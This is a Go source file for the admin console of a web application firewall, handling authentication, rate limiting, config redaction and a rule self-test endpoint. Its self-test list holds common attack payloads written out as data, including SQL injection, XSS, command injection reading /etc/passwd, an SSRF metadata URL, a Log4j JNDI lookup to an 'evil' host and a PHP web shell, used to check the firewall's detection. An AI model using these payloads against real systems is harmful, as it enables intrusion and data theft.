package admin

import (
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"mime"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"runtime/debug"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"fbiwaf/internal/approval"
	"fbiwaf/internal/audit"
	"fbiwaf/internal/autoevolve"
	"fbiwaf/internal/baseline"
	"fbiwaf/internal/bot"
	"fbiwaf/internal/cc"
	"fbiwaf/internal/cluster"
	"fbiwaf/internal/cmsprofile"
	"fbiwaf/internal/config"
	"fbiwaf/internal/geoip"
	"fbiwaf/internal/policyir"
	"fbiwaf/internal/rules"
	"fbiwaf/internal/seclang"
	"fbiwaf/internal/tx"
	"fbiwaf/internal/update"
	"fbiwaf/internal/zeroday"
)

const (
	// MaxBodyBytes caps every management request body. The console only ever
	// sends a serialized config, which is far smaller than this.
	MaxBodyBytes = 1 << 20
	// failLimit / failWindow configure the per-IP authentication limiter.
	failLimit  = 10
	failWindow = time.Minute
	// maxEvents caps /api/events?n= so a single call cannot allocate freely.
	maxEvents = 1000
	// maxRuleFileBytes caps one rules file read on /api/reload.
	maxRuleFileBytes = 8 << 20
	// maxRuleTotalBytes caps the whole reload batch.
	maxRuleTotalBytes = 32 << 20
	// maxLogField truncates attacker-controlled strings before they reach logs.
	maxLogField = 512
)

// Runtime is the slice of the site runtime the console needs.
type Runtime interface {
	Reload(*config.Config)
	Config() *config.Config
	Engine() *rules.Engine
	Log() *audit.Logger
	CCStats() (limited, banned, passed int64, tracked int)
	BanIP(ip string, seconds int) error
	// CCBans 返回当前封禁表，Unban 解封单个 IP。
	CCBans() []cc.BanInfo
	Unban(ip string) bool
}

// Server exposes the management API and UI.
type Server struct {
	rt       Runtime
	path     string
	lim      *failLimiter
	now      func() time.Time
	configMu sync.Mutex
	webhook  *webhookDispatcher
	// up 是订阅更新器，未启用订阅时为 nil（相关接口返回 409 并说明原因）。
	up     *update.Updater
	shield *consoleShield
	nodes  interface {
		List() []cluster.Node
		TTL() time.Duration
		Self() (string, bool)
	}
	// 导出任务序号（§12.1 job_id）：exp-YYYYMMDD-NNNN，按自然日从 0001 重新计数。
	jobMu  sync.Mutex
	jobDay string
	jobSeq int

	// 统一内化内核管理组件（PolicyIR / CMS 26+ / GeoIP-IDC / 假蜘蛛 rDNS / 双人审批 / OWASP CRS 4.x / 行为基线）
	policyIR    *policyir.Store
	cms         *cmsprofile.Registry
	geo         *geoip.Engine
	spider      *bot.SpiderVerifier
	approvals   *approval.Manager
	crs4        *seclang.CRS4Catalog
	baselineEng *baseline.Engine
	autoEvolve  *autoevolve.Engine
	zeroDay     *zeroday.Shield
}

// SetUpdater attaches the subscription updater built by the host program.
func (s *Server) SetUpdater(u *update.Updater) { s.up = u }

// SetNodeRegistry attaches the bounded mTLS registry used by /api/v1/nodes.
func (s *Server) SetNodeRegistry(r interface {
	List() []cluster.Node
	TTL() time.Duration
	Self() (string, bool)
}) {
	s.nodes = r
}

// New builds the console.
func New(rt Runtime, cfg *config.Config, cfgPath string) *Server {
	var (
		pir    *policyir.Store
		cmsReg *cmsprofile.Registry
		geoEng *geoip.Engine
		spVer  *bot.SpiderVerifier
	)
	if provider, ok := rt.(interface{ PolicyIR() *policyir.Store }); ok {
		pir = provider.PolicyIR()
	}
	if pir == nil {
		pir = policyir.NewStore()
	}
	if provider, ok := rt.(interface{ CMSProfiles() *cmsprofile.Registry }); ok {
		cmsReg = provider.CMSProfiles()
	}
	if cmsReg == nil {
		cmsReg = cmsprofile.NewRegistry()
	}
	if provider, ok := rt.(interface{ GeoIP() *geoip.Engine }); ok {
		geoEng = provider.GeoIP()
	}
	if geoEng == nil {
		geoPol := geoip.Policy{Action: "block"}
		if cfg != nil {
			geoPol.CountryBlock = append([]string(nil), cfg.ACL.CountryBlock...)
			geoPol.CountryAllow = append([]string(nil), cfg.ACL.CountryAllow...)
			geoPol.Enabled = len(geoPol.CountryBlock) > 0 || len(geoPol.CountryAllow) > 0
		}
		geoEng = geoip.NewEngine(geoPol)
	}
	if provider, ok := rt.(interface{ SpiderVerifier() *bot.SpiderVerifier }); ok {
		spVer = provider.SpiderVerifier()
	}
	if spVer == nil {
		spVer = bot.NewSpiderVerifier(bot.SpiderPolicy{Enabled: false, Action: "observe"})
	}
	crsCat := seclang.NewCRS4Catalog()
	if cfg != nil {
		crsCat.UpdatePolicy(seclang.CRS4Policy{
			ParanoiaLevel:     cfg.Rules.Paranoia,
			InboundThreshold:  cfg.Rules.InboundThreshold,
			OutboundThreshold: cfg.Rules.OutboundThreshold,
		}, nil)
	}
	var baseEng *baseline.Engine
	if provider, ok := rt.(interface{ Baseline() *baseline.Engine }); ok {
		baseEng = provider.Baseline()
	}
	if baseEng == nil {
		baseEng = baseline.NewEngine(baseline.Config{Enabled: true, MinLearningSamples: 50, LengthDriftRatio: 4.0, RASPReverseBan: true, RASPAutoBanSec: 1800})
	}
	var evoEng *autoevolve.Engine
	if provider, ok := rt.(interface{ AutoEvolve() *autoevolve.Engine }); ok {
		evoEng = provider.AutoEvolve()
	}
	if evoEng == nil {
		evoEng = autoevolve.NewEngine(autoevolve.DefaultConfig())
	}
	var zdShield *zeroday.Shield
	if provider, ok := rt.(interface{ ZeroDay() *zeroday.Shield }); ok {
		zdShield = provider.ZeroDay()
	}
	if zdShield == nil {
		zdShield = zeroday.NewShield(zeroday.DefaultConfig())
	}
	s := &Server{
		rt:          rt,
		path:        cfgPath,
		lim:         newFailLimiter(failLimit, failWindow),
		now:         time.Now,
		shield:      newConsoleShield(),
		policyIR:    pir,
		cms:         cmsReg,
		geo:         geoEng,
		spider:      spVer,
		approvals:   approval.NewManager(false),
		crs4:        crsCat,
		baselineEng: baseEng,
		autoEvolve:  evoEng,
		zeroDay:     zdShield,
	}
	if cfg != nil && pir.Load() == nil {
		s.recompilePolicyIR(cfg, "startup")
	}
	s.startWebhook()
	return s
}

// Close shuts down background management-plane workers.
func (s *Server) Close() {
	if s.webhook != nil {
		s.webhook.Close()
	}
}

// Handler returns the admin handler with hardening middleware applied.
//
// Every route except GET /healthz requires Basic authentication; unknown paths
// fall through to "/" which also authenticates before answering 404.
func (s *Server) Handler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/healthz", s.handleHealth)
	mux.HandleFunc("/metrics", s.handleMetrics)
	mux.HandleFunc("/bigscreen", s.handleBigscreen)
	mux.HandleFunc("/bigscreen/data", s.handleBigscreen)
	mux.HandleFunc("/swagger/", s.handleSwagger)
	mux.HandleFunc("/api/overview", s.auth(s.handleOverview))
	mux.HandleFunc("/api/sites", s.auth(s.handleSites))
	mux.HandleFunc("/api/rules", s.auth(s.handleRules))
	mux.HandleFunc("/api/events", s.auth(s.handleEvents))
	mux.HandleFunc("/api/config", s.auth(s.handleConfig))
	mux.HandleFunc("/api/reload", s.auth(s.handleReload))
	mux.HandleFunc("/api/ban", s.auth(s.handleBan))
	mux.HandleFunc("/api/test", s.auth(s.handleTest))
	mux.HandleFunc("/api/system", s.auth(s.handleSystem))
	mux.HandleFunc("/api/sites/", s.auth(s.handleSiteOne))
	mux.HandleFunc("/api/rules/items", s.auth(s.handleRuleItems))
	mux.HandleFunc("/api/rules/disable", s.auth(s.handleRuleDisable))
	mux.HandleFunc("/api/rules/enable", s.auth(s.handleRuleEnable))
	mux.HandleFunc("/api/rules/reload", s.auth(s.handleReload))
	mux.HandleFunc("/api/rules/validate", s.auth(s.handleRuleValidate))
	mux.HandleFunc("/api/rules/files", s.auth(s.handleRuleFiles))
	mux.HandleFunc("/api/rules/file", s.auth(s.handleRuleFile))
	mux.HandleFunc("/api/acl", s.auth(s.handleACL))
	mux.HandleFunc("/api/cc", s.auth(s.handleCC))
	mux.HandleFunc("/api/cc/under-attack", s.auth(s.handleCCUnderAttack))
	mux.HandleFunc("/api/cc/bans", s.auth(s.handleCCBans))
	mux.HandleFunc("/api/cc/ban", s.auth(s.handleCCBan))
	mux.HandleFunc("/api/cc/unban", s.auth(s.handleCCUnban))
	mux.HandleFunc("/api/defense", s.auth(s.handleDefense))
	mux.HandleFunc("/api/audit/stats", s.auth(s.handleAuditStats))
	mux.HandleFunc("/api/audit/export", s.auth(s.handleAuditExport))
	mux.HandleFunc("/api/password", s.auth(s.handlePassword))
	mux.HandleFunc("/api/subscribe", s.auth(s.handleSubscribe))
	mux.HandleFunc("/api/subscribe/check", s.auth(s.handleSubCheck))
	mux.HandleFunc("/api/subscribe/stage", s.auth(s.handleSubStage))
	mux.HandleFunc("/api/subscribe/apply-candidate", s.auth(s.handleSubApplyCandidate))
	mux.HandleFunc("/api/subscribe/apply", s.auth(s.handleSubApply))
	mux.HandleFunc("/api/subscribe/rollback", s.auth(s.handleSubRollback))
	mux.HandleFunc("/api/selftest", s.auth(s.handleSelfTest))
	mux.HandleFunc("/console-preview/", s.handleResponsePagePreview)
	mux.HandleFunc("/", s.handleUI)
	legacy := s.harden(mux)
	return s.identityGateway(s.shield.wrap(s, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/v1" || strings.HasPrefix(r.URL.Path, "/api/v1/") {
			s.serveV1(w, r)
			return
		}
		legacy.ServeHTTP(w, r)
	})))
}

// harden adds the response header policy, the panic barrier and the request
// body policy. It deliberately emits no Access-Control-Allow-* header: the
// console is not a cross-origin API.
func (s *Server) harden(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h := w.Header()
		h.Set("X-Content-Type-Options", "nosniff")
		h.Set("Cache-Control", "no-store")
		h.Set("Pragma", "no-cache")
		h.Set("X-Frame-Options", "DENY")
		h.Set("Referrer-Policy", "no-referrer")

		defer func() {
			if rec := recover(); rec != nil {
				s.reportPanic(r, rec)
				// The stack trace goes to the process log only.
				http.Error(w, "内部错误", http.StatusInternalServerError)
			}
		}()

		if r.Method != http.MethodGet && r.Method != http.MethodHead && r.Method != http.MethodOptions {
			// A bodyless write (DELETE /api/sites/x, POST /api/cc/unban) has no
			// payload to type. Only requests that actually carry bytes must be
			// JSON: refusing them with 415 makes normal REST calls unusable.
			if r.ContentLength > 0 {
				ct := r.Header.Get("Content-Type")
				mt, _, err := mime.ParseMediaType(ct)
				if err != nil || mt != "application/json" {
					http.Error(w, "Content-Type 必须是 application/json", http.StatusUnsupportedMediaType)
					return
				}
			}
			r.Body = http.MaxBytesReader(w, r.Body, MaxBodyBytes)
		}
		next.ServeHTTP(w, r)
	})
}

// reportPanic turns a recovered panic into an audit event. The value and the
// stack never leave the process.
func (s *Server) reportPanic(r *http.Request, rec any) {
	log.Printf("[admin] panic recovered on %s %s: %v\n%s",
		sanitize(r.Method), sanitize(r.URL.Path), rec, debug.Stack())
	lg := s.rt.Log()
	if lg == nil {
		return
	}
	lg.Write(audit.Event{
		Time:     s.now(),
		ID:       tx.NewID(),
		Site:     "admin",
		ClientIP: peerIP(r).String(),
		Method:   sanitize(r.Method),
		URI:      sanitize(r.RequestURI),
		Host:     sanitize(r.Host),
		Status:   http.StatusInternalServerError,
		Action:   "error",
		RuleID:   "internal/panic",
		Msg:      "管理面 panic 已恢复",
		UA:       sanitize(r.UserAgent()),
	})
}

// auth wraps a handler with the management-plane access checks.
func (s *Server) auth(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		ip := peerIP(r)
		key := ip.String()
		now := s.now()

		if !s.lim.allow(key, now) {
			w.Header().Set("Retry-After", strconv.Itoa(int(failWindow/time.Second)))
			http.Error(w, "认证失败次数过多，请稍后再试", http.StatusTooManyRequests)
			return
		}

		cfg := s.rt.Config()
		if cfg == nil {
			http.Error(w, "配置未就绪", http.StatusServiceUnavailable)
			return
		}
		if st := checkAccess(r, ip, cfg); st != 0 {
			s.lim.fail(key, now)
			if st == http.StatusUnauthorized && r.Header.Get("X-Requested-With") != "XMLHttpRequest" {
				w.Header().Set("WWW-Authenticate", `Basic realm="FBI-WAF Console", charset="UTF-8"`)
			}
			http.Error(w, http.StatusText(st), st)
			return
		}
		s.lim.reset(key)
		if r.Method != http.MethodGet && r.Method != http.MethodHead && r.Method != http.MethodOptions {
			if origin := r.Header.Get("Origin"); origin != "" {
				u, err := url.Parse(origin)
				scheme := "http"
				if r.TLS != nil {
					scheme = "https"
				}
				if err != nil || u.Host != r.Host || u.Scheme != scheme {
					http.Error(w, "cross-origin mutation denied", http.StatusForbidden)
					return
				}
			}
			if r.Header.Get("Sec-Fetch-Site") == "cross-site" {
				http.Error(w, "cross-site mutation denied", http.StatusForbidden)
				return
			}
		}
		next(w, r)
	}
}

// checkAccess returns 0 on success or the HTTP status to reject with.
//
// Both the username and the password are compared in constant time and the
// password hash is always evaluated, so a wrong username costs the same as a
// wrong password.
func checkAccess(r *http.Request, ip netip.Addr, cfg *config.Config) int {
	if len(cfg.Admin.ManagementAllowedCIDR) > 0 {
		allowed := false
		for _, c := range cfg.Admin.ManagementAllowedCIDR {
			c = strings.TrimSpace(c)
			if p, err := netip.ParsePrefix(c); err == nil && p.Contains(ip) {
				allowed = true
				break
			}
			if a, err := netip.ParseAddr(c); err == nil && a == ip.Unmap() {
				allowed = true
				break
			}
		}
		if !allowed {
			return http.StatusForbidden
		}
	}

	user, pass, ok := r.BasicAuth()
	if !ok {
		// Still run the hash: an unauthenticated probe must not be cheap.
		_ = VerifyPassword(cfg.Admin.Password, "")
		return http.StatusUnauthorized
	}
	userOK := ConstantTimeEqual(user, cfg.Admin.User)
	passOK := VerifyPassword(cfg.Admin.Password, pass)
	if !IsSecurePasswordHash(strings.TrimSpace(cfg.Admin.Password)) && !cfg.Admin.AllowPlain {
		passOK = false
	}
	if !(userOK && passOK) {
		return http.StatusUnauthorized
	}
	return 0
}

// handleHealth is the only unauthenticated route. It reports liveness only.
func (s *Server) handleHealth(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodGet, http.MethodHead) {
		return
	}
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(http.StatusOK)
	_, _ = io.WriteString(w, `{"status":"ok"}`)
}

func (s *Server) handleOverview(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodGet) {
		return
	}
	cfg := s.rt.Config()
	st := s.rt.Engine().Stats()
	total, blocked, passed := s.rt.Log().Stats()
	limited, banned, chal, tracked := s.rt.CCStats()
	geo, geoSource := geoDistribution(s.rt.Log().Recent(5000))
	writeJSON(w, map[string]any{
		"version":  config.Version,
		"uptime_s": int(time.Since(startedAt).Seconds()),
		"mode":     cfg.Mode,
		"rules":    st,
		"traffic":  map[string]int64{"total": total, "blocked": blocked, "passed": passed},
		"cc":       map[string]any{"limited": limited, "banned": banned, "challenge_passed": chal, "tracked_ips": tracked},
		"sites":    len(cfg.Sites),
		// 总览仪表盘的「来源地理分布」：有 IP 库时按国家，没有时退化为
		// /16 前缀分桶，保证图里永远有数据而不是空图。
		"geo_distribution": geo,
		"geo_source":       geoSource,
		"audit":            map[string]int64{"rate_skipped": s.rt.Log().RateSkipped()},
	})
}

// geoDistribution buckets recent audit traffic by country when the IP
// database knows the address, and by /16 prefix otherwise.
func geoDistribution(events []audit.Event) ([]map[string]any, string) {
	countries := map[string]int{}
	prefixes := map[string]int{}
	for _, ev := range events {
		if ev.Country != "" {
			countries[ev.Country]++
		}
		if p := prefix16(ev.ClientIP); p != "" {
			prefixes[p]++
		}
	}
	source := "prefix16"
	counts := prefixes
	if len(countries) > 0 {
		source = "country"
		counts = countries
	}
	out := make([]map[string]any, 0, len(counts))
	for k, v := range counts {
		out = append(out, map[string]any{"key": k, "count": v})
	}
	sort.Slice(out, func(i, j int) bool {
		return out[i]["count"].(int) > out[j]["count"].(int)
	})
	if len(out) > 32 {
		out = out[:32]
	}
	return out, source
}

func prefix16(ip string) string {
	a, err := netip.ParseAddr(ip)
	if err != nil {
		return ""
	}
	if a.Is4() {
		b := a.As4()
		return fmt.Sprintf("%d.%d.0.0/16", b[0], b[1])
	}
	p, err := a.Unmap().Prefix(48)
	if err != nil {
		return ""
	}
	return p.String()
}

var startedAt = time.Now()

func (s *Server) handleSites(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		s.handleSiteCreate(w, r)
		return
	}
	if !allowMethod(w, r, http.MethodGet) {
		return
	}
	cfg := s.rt.Config()
	type row struct {
		ID       string   `json:"id"`
		Name     string   `json:"name"`
		Domains  []string `json:"domains"`
		Upstream string   `json:"upstream"`
		Mode     string   `json:"mode"`
		Dynamic  bool     `json:"dynamic"`
		CC       bool     `json:"cc"`
	}
	rows := make([]row, 0, len(cfg.Sites))
	for _, x := range cfg.Sites {
		rows = append(rows, row{x.ID, x.Name, x.Domains, x.Upstream, string(x.Mode), x.Dynamic, x.CC.Enabled})
	}
	writeJSON(w, map[string]any{"sites": rows})
}

func (s *Server) handleRules(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodGet) {
		return
	}
	writeJSON(w, s.rt.Engine().Stats())
}

func (s *Server) handleEvents(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodGet) {
		return
	}
	n, _ := strconv.Atoi(r.URL.Query().Get("n"))
	if n <= 0 {
		n = 100
	}
	if n > maxEvents {
		n = maxEvents
	}
	writeJSON(w, map[string]any{"events": s.rt.Log().Recent(n)})
}

// redactConfig returns a copy of c with every credential replaced. The
// console never needs the real values back, and a copy keeps the live config
// untouched.
func redactConfig(c *config.Config) *config.Config {
	cp := *c
	cp.Admin.Password = RedactedPassword
	cp.Admin.Secret = RedactedPassword
	cp.Admin.APIToken = RedactedPassword
	cp.Sync.Token = RedactedPassword
	cp.Webhook.Secret = RedactedPassword
	cp.Accounts = append([]config.ManagementAccount(nil), c.Accounts...)
	for i := range cp.Accounts {
		cp.Accounts[i].PasswordHash = RedactedPassword
		cp.Accounts[i].TokenHash = RedactedPassword
	}
	cp.ConsoleUsers = append([]config.ConsoleUser(nil), c.ConsoleUsers...)
	for i := range cp.ConsoleUsers {
		if cp.ConsoleUsers[i].PasswordHash != "" {
			cp.ConsoleUsers[i].PasswordHash = RedactedPassword
		}
	}
	if c.APIShield != nil && c.APIShield.JWTHMACSecret != "" {
		ac := *c.APIShield
		ac.JWTHMACSecret = RedactedPassword
		cp.APIShield = &ac
	}
	if len(c.Sites) > 0 {
		cp.Sites = append([]config.Site(nil), c.Sites...)
		for i := range cp.Sites {
			if cp.Sites[i].APIShield != nil && cp.Sites[i].APIShield.JWTHMACSecret != "" {
				ac := *cp.Sites[i].APIShield
				ac.JWTHMACSecret = RedactedPassword
				cp.Sites[i].APIShield = &ac
			}
			if cp.Sites[i].OriginAuthSecret != "" {
				cp.Sites[i].OriginAuthSecret = RedactedPassword
			}
		}
	}
	return &cp
}

func (s *Server) handleConfig(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet, http.MethodHead:
		writeJSON(w, redactConfig(s.rt.Config()))
	case http.MethodPut, http.MethodPost:
		s.configMu.Lock()
		defer s.configMu.Unlock()
		body, err := io.ReadAll(r.Body)
		if err != nil {
			var tooBig *http.MaxBytesError
			if errors.As(err, &tooBig) {
				http.Error(w, "请求体超过 1 MiB", http.StatusRequestEntityTooLarge)
				return
			}
			http.Error(w, "读取请求体失败", http.StatusBadRequest)
			return
		}
		body, err = s.restoreConfigSecrets(body)
		if err != nil {
			http.Error(w, "配置 JSON 无效", http.StatusBadRequest)
			return
		}
		c, err := config.Decode(body)
		if err != nil {
			http.Error(w, "配置无效: "+err.Error(), http.StatusBadRequest)
			return
		}
		if err := CheckCredentials(c.Admin); err != nil {
			http.Error(w, "配置无效: "+err.Error(), http.StatusBadRequest)
			return
		}
		if err := s.saveAndReload(c); err != nil {
			log.Printf("[admin] 保存配置失败: %v", err)
			http.Error(w, "保存配置或策略失败", http.StatusServiceUnavailable)
			return
		}
		writeJSON(w, map[string]string{"status": "saved"})
	default:
		methodNotAllowed(w, http.MethodGet, http.MethodPut, http.MethodPost)
	}
}

func (s *Server) handleReload(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodPost) {
		return
	}
	if !decodeJSON(w, r, nil) {
		return
	}
	if err := s.reloadRulesFromDisk(); err != nil {
		log.Printf("[admin] 重载失败，保留旧规则: %v", err)
		s.fail(w, "规则集不可用，生效规则未改变", http.StatusServiceUnavailable)
		return
	}
	st := s.rt.Engine().Stats()
	writeJSON(w, map[string]any{
		"status":  "reloaded",
		"rules":   st.Rules,
		"chained": st.Chained,
	})
}

func (s *Server) handleBan(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodPost) {
		return
	}
	var req struct {
		IP      string `json:"ip"`
		Seconds int    `json:"seconds"`
	}
	if !decodeJSON(w, r, &req) {
		return
	}
	addr, err := netip.ParseAddr(strings.TrimSpace(req.IP))
	if err != nil {
		http.Error(w, "ip 非法", http.StatusBadRequest)
		return
	}
	sec := req.Seconds
	if sec <= 0 {
		sec = 600
	}
	if sec > 86400 {
		sec = 86400
	}
	if err := s.rt.BanIP(addr.String(), sec); err != nil {
		// Never echo the runtime error: it names internal state.
		log.Printf("[admin] 封禁 %s 失败: %v", addr, err)
		http.Error(w, "封禁失败", http.StatusInternalServerError)
		return
	}
	writeJSON(w, map[string]any{"status": "banned", "ip": addr.String(), "seconds": sec})
}

// selfTestCases drive the /api/test endpoint.
var selfTestCases = []struct {
	Name  string
	Value string
	Type  string
}{
	{"SQLi 布尔盲注", "' or 1=1-- -", "sqli"},
	{"SQLi UNION", "1 union select username,password from users", "sqli"},
	{"SQLi 时间盲注", "1' and sleep(5)#", "sqli"},
	{"XSS script", "<script>alert(document.cookie)</script>", "xss"},
	{"XSS 事件", `<img src=x onerror=alert(1)>`, "xss"},
	{"RCE 管道", "; cat /etc/passwd", "rce"},
	{"RCE 反引号", "`id`", "rce"},
	{"LFI 穿越", "../../../../etc/passwd", "lfi"},
	{"LFI wrapper", "php://filter/convert.base64-encode/resource=index.php", "lfi"},
	{"SSRF 元数据", "http://169.254.169.254/latest/meta-data/", "ssrf"},
	{"Log4j", "${jndi:ldap://evil/a}", "rce"},
	{"SSTI", "{{7*7}}", "ssti"},
	{"XXE", `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>`, "xxe"},
	{"反序列化", "rO0ABXNyABFqYXZhLmxhbmcuUnVudGltZQ==", "deserialization"},
	{"WebShell", "<?php eval($_POST['c']); ?>", "webshell"},
	{"正常请求", "hello world", ""},
}

func (s *Server) handleTest(w http.ResponseWriter, r *http.Request) {
	if !allowMethod(w, r, http.MethodPost) {
		return
	}
	if !decodeJSON(w, r, nil) {
		return
	}
	type result struct {
		Name  string `json:"name"`
		Type  string `json:"expected"`
		Hit   bool   `json:"hit"`
		Score int    `json:"score"`
		Rules string `json:"rule"`
	}
	out := make([]result, 0, len(selfTestCases))
	for _, c := range selfTestCases {
		t := tx.New()
		t.SiteID = "selftest"
		t.Method = "GET"
		t.Path = "/search"
		t.RequestURI = "/search?q=" + c.Value
		t.Args.Add("q", c.Value, "get")
		t.Header = http.Header{}
		t.Header.Set("User-Agent", "Mozilla/5.0")
		s.rt.Engine().Evaluate(t, 1)
		s.rt.Engine().Evaluate(t, 2)
		s.rt.Engine().EvaluateSemantic(t)
		out = append(out, result{
			Name: c.Name, Type: c.Type, Hit: t.Action == "deny",
			Score: t.Score, Rules: t.RuleID,
		})
	}
	writeJSON(w, map[string]any{"cases": out})
}

// decodeJSON reads at most MaxBodyBytes from the request body. A nil target
// means "this action takes no parameters"; an empty body is accepted.
func decodeJSON(w http.ResponseWriter, r *http.Request, v any) bool {
	if v == nil {
		_, err := io.Copy(io.Discard, io.LimitReader(r.Body, MaxBodyBytes+1))
		if err != nil {
			var tooBig *http.MaxBytesError
			if errors.As(err, &tooBig) {
				http.Error(w, "请求体超过 1 MiB", http.StatusRequestEntityTooLarge)
				return false
			}
			http.Error(w, "读取请求体失败", http.StatusBadRequest)
			return false
		}
		return true
	}
	dec := json.NewDecoder(r.Body)
	dec.DisallowUnknownFields()
	switch err := dec.Decode(v); {
	case errors.Is(err, io.EOF):
		return true
	case err != nil:
		var tooBig *http.MaxBytesError
		if errors.As(err, &tooBig) {
			http.Error(w, "请求体超过 1 MiB", http.StatusRequestEntityTooLarge)
			return false
		}
		http.Error(w, "请求体不是合法 JSON", http.StatusBadRequest)
		return false
	}
	return true
}

func allowMethod(w http.ResponseWriter, r *http.Request, methods ...string) bool {
	for _, m := range methods {
		if r.Method == m || (m == http.MethodGet && r.Method == http.MethodHead) {
			return true
		}
	}
	methodNotAllowed(w, methods...)
	return false
}

func methodNotAllowed(w http.ResponseWriter, methods ...string) {
	w.Header().Set("Allow", strings.Join(methods, ", "))
	http.Error(w, "方法不允许", http.StatusMethodNotAllowed)
}

func writeJSON(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	enc := json.NewEncoder(w)
	enc.SetIndent("", "  ")
	_ = enc.Encode(v)
}

// peerIP is the TCP peer address. The management plane never trusts
// X-Forwarded-For: a spoofable client address would let one attacker both
// bypass management_allowed_cidr and reset the auth failure counter at will.
func peerIP(r *http.Request) netip.Addr {
	if ap, err := netip.ParseAddrPort(r.RemoteAddr); err == nil {
		return ap.Addr().Unmap()
	}
	if host, _, err := net.SplitHostPort(r.RemoteAddr); err == nil {
		if a, err := netip.ParseAddr(host); err == nil {
			return a.Unmap()
		}
	}
	if a, err := netip.ParseAddr(r.RemoteAddr); err == nil {
		return a.Unmap()
	}
	return netip.Addr{}
}

// sanitize strips control characters and truncates, so attacker-controlled
// text cannot forge log lines or flood the audit ring.
func sanitize(s string) string {
	if s == "" {
		return s
	}
	var b strings.Builder
	b.Grow(len(s))
	n := 0
	for _, r := range s {
		if r < 0x20 || r == 0x7f {
			r = ' '
		}
		b.WriteRune(r)
		n++
		if n >= maxLogField {
			break
		}
	}
	return b.String()
}

// ListenAddr normalises a listen address.
func ListenAddr(a string) string {
	if a == "" {
		return "127.0.0.1:9443"
	}
	if _, _, err := net.SplitHostPort(a); err != nil && !strings.HasPrefix(a, ":") {
		return ":" + a
	}
	return a
}
